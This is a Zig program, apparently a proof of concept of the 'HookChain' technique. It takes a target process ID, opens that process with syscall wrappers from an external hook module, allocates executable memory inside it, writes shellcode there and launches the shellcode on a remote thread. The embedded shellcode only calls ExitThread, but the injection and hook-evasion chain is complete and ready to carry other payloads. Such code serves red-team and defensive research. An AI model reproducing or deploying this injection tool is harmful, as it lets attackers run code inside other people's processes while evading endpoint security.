const std = @import("std");
const windows = std.os.windows;

// Import Windows types and constants
const NTSTATUS = i32;
const HANDLE = windows.HANDLE;
const PVOID = ?*anyopaque;
const BOOL = c_int;
const DWORD = u32;
const ULONG = u32;
const SIZE_T = usize;

const NT_SUCCESS = 0;
const PROCESS_VM_WRITE = 0x0020;
const PROCESS_VM_OPERATION = 0x0008;
const PROCESS_CREATE_THREAD = 0x0002;
const MEM_COMMIT = 0x1000;
const MEM_RESERVE = 0x2000;
const PAGE_EXECUTE_READ = 0x20;

// Windows structures (simplified versions)
const OBJECT_ATTRIBUTES = extern struct {
    Length: ULONG,
    RootDirectory: HANDLE,
    ObjectName: ?*anyopaque,
    Attributes: ULONG,
    SecurityDescriptor: ?*anyopaque,
    SecurityQualityOfService: ?*anyopaque,
};

const CLIENT_ID = extern struct {
    UniqueProcess: ?*anyopaque,
    UniqueThread: ?*anyopaque,
};

// External C functions from hook.c
extern "c" fn InitApi() callconv(.c) BOOL;
extern "c" fn HGetProcAddress2(imageName: [*:0]const u8, procName: [*:0]const u8) callconv(.c) ?*anyopaque;

// External assembly functions
extern "c" fn RtlAllocateHeapStub(heap: ?*anyopaque, flags: ULONG, size: SIZE_T) callconv(.c) ?*anyopaque;
extern "c" fn RtlProcessHeap() callconv(.c) ?*anyopaque;
extern "c" fn SetDebug(enabled: BOOL) callconv(.c) void;

// Syscall wrappers from hook.c
extern "c" fn NtOpenProcess(
    ProcessHandle: *HANDLE,
    AccessMask: ULONG,
    ObjectAttributes: *OBJECT_ATTRIBUTES,
    ClientId: *CLIENT_ID,
) callconv(.c) NTSTATUS;

extern "c" fn NtAllocateVirtualMemory(
    ProcessHandle: HANDLE,
    BaseAddress: *?*anyopaque,
    ZeroBits: usize,
    RegionSize: *SIZE_T,
    AllocationType: ULONG,
    Protect: ULONG,
) callconv(.c) NTSTATUS;

// Windows API functions
extern "kernel32" fn WriteProcessMemory(
    hProcess: HANDLE,
    lpBaseAddress: ?*anyopaque,
    lpBuffer: *const anyopaque,
    nSize: SIZE_T,
    lpNumberOfBytesWritten: ?*SIZE_T,
) callconv(.c) BOOL;

extern "kernel32" fn CreateRemoteThreadEx(
    hProcess: HANDLE,
    lpThreadAttributes: ?*anyopaque,
    dwStackSize: SIZE_T,
    lpStartAddress: ?*anyopaque,
    lpParameter: ?*anyopaque,
    dwCreationFlags: DWORD,
    lpAttributeList: ?*anyopaque,
    lpThreadId: ?*DWORD,
) callconv(.c) ?HANDLE;

extern "kernel32" fn GetLastError() callconv(.c) DWORD;

const HEAP_ZERO_MEMORY = 0x00000008;

pub fn main() !u8 {
    // Zig 0.15.1 I/O pattern - need buffers
    var stdout_buffer: [4096]u8 = undefined;
    var stdout_writer = std.fs.File.stdout().writer(&stdout_buffer);

    // Parse PID from command line arguments
    var gpa = std.heap.GeneralPurposeAllocator(.{}){};
    defer _ = gpa.deinit();
    const allocator = gpa.allocator();

    const args = try std.process.argsAlloc(allocator);
    defer std.process.argsFree(allocator, args);

    // Require PID as command-line argument
    if (args.len < 2) {
        try stdout_writer.interface.print("Usage: {s} <PID>\n", .{args[0]});
        return 1;
    }

    const pid = std.fmt.parseInt(DWORD, args[1], 10) catch {
        try stdout_writer.interface.print("[!] Invalid PID: {s}\n", .{args[1]});
        return 1;
    };

    // Initialize HookChain
    try stdout_writer.interface.print("\n[+] Creating HookChain implants\n", .{});
    if (InitApi() == 0) {
        try stdout_writer.interface.print("[!] Failed to initialize API\n", .{});
        return 1;
    }

    try stdout_writer.interface.print("\n[+] HookChain implanted! \\o/\n\n", .{});
    try stdout_writer.interface.print("[*] Opening process PID {d}\n", .{pid});

    // Allocate structures on heap
    const heap = RtlProcessHeap();

    const obj_attr = @as(*OBJECT_ATTRIBUTES, @ptrCast(@alignCast(RtlAllocateHeapStub(heap, HEAP_ZERO_MEMORY, @sizeOf(OBJECT_ATTRIBUTES)) orelse {
        try stdout_writer.interface.print("[!] Failed to allocate OBJECT_ATTRIBUTES\n", .{});
        return 1;
    })));

    const client_id = @as(*CLIENT_ID, @ptrCast(@alignCast(RtlAllocateHeapStub(heap, HEAP_ZERO_MEMORY, @sizeOf(CLIENT_ID)) orelse {
        try stdout_writer.interface.print("[!] Failed to allocate CLIENT_ID\n", .{});
        return 1;
    })));

    // Set up CLIENT_ID with target PID
    client_id.UniqueProcess = @ptrFromInt(pid);
    client_id.UniqueThread = null;

    // Open process handle
    var h_process: HANDLE = undefined;
    const status = NtOpenProcess(&h_process, PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_CREATE_THREAD, obj_attr, client_id);

    if (status != NT_SUCCESS) {
        try stdout_writer.interface.print("[!] Failed to open process: Status = 0x{X:0>8}\n", .{@as(u32, @bitCast(status))});
        return 1;
    }

    try stdout_writer.interface.print("[*] Process handle: 0x{X}\n", .{@intFromPtr(h_process)});

    // Allocate memory in remote process
    var shell_address: ?*anyopaque = null;
    var mem_size: SIZE_T = 0x1000;

    const alloc_status = NtAllocateVirtualMemory(h_process, &shell_address, 0, &mem_size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READ);

    if (alloc_status != NT_SUCCESS) {
        try stdout_writer.interface.print("[!] Failed to allocate memory: Status = 0x{X:0>8}\n", .{@as(u32, @bitCast(alloc_status))});
        return 1;
    }

    try stdout_writer.interface.print("[*] Allocated memory at: 0x{X}\n", .{@intFromPtr(shell_address)});

    // Build shellcode using stack-allocated buffer
    var sc_buffer: [512]u8 = undefined;
    const sc = try buildShellcode(&sc_buffer);

    try stdout_writer.interface.print("[*] Writing {d} bytes of shellcode\n", .{sc.len});

    // Write shellcode to remote process
    if (WriteProcessMemory(h_process, shell_address, sc.ptr, sc.len, null) == 0) {
        try stdout_writer.interface.print("[!] Failed to write shellcode: Error = 0x{X}\n", .{GetLastError()});
        return 1;
    }

    try stdout_writer.interface.print("[*] Creating remote thread\n", .{});

    const h_thread = CreateRemoteThreadEx(h_process, null, 0, shell_address, null, 0, null, null);

    if (h_thread == null) {
        try stdout_writer.interface.print("[!] Failed to create remote thread: Error = 0x{X}\n", .{GetLastError()});
        return 1;
    }

    // Disable debug output
    SetDebug(0);

    try stdout_writer.interface.print("[+] Injection successful!\n", .{});
    try stdout_writer.interface.print("\nhookchain technique by m4v3r1ck\n", .{});

    return 0;
}

/// Build shellcode using ArrayList with stack-allocated buffer
/// Each assembly instruction kept on one line for readability
fn buildShellcode(stack_buffer: []u8) ![]const u8 {
    var fba = std.heap.FixedBufferAllocator.init(stack_buffer);
    const allocator = fba.allocator();
    var sc = std.ArrayList(u8){};

    // Get address of ExitThread
    const exit_thread_ptr = HGetProcAddress2("Kernel32", "ExitThread");
    const exit_thread_addr = @intFromPtr(exit_thread_ptr);

    // Build shellcode - one instruction per line
    try sc.appendSlice(allocator, &[_]u8{ 0x48, 0x31, 0xC9 }); // xor rcx, rcx (ExitCode = 0)
    try sc.appendSlice(allocator, &[_]u8{ 0x48, 0xB8 }); // mov rax, <imm64>

    // Embed ExitThread address as 8 bytes (little-endian)
    var addr_bytes: [8]u8 = undefined;
    std.mem.writeInt(u64, &addr_bytes, exit_thread_addr, .little);
    try sc.appendSlice(allocator, &addr_bytes);

    try sc.appendSlice(allocator, &[_]u8{ 0xFF, 0xD0 }); // call rax
    try sc.appendSlice(allocator, &[_]u8{0xCC}); // int3

    return sc.items;
}
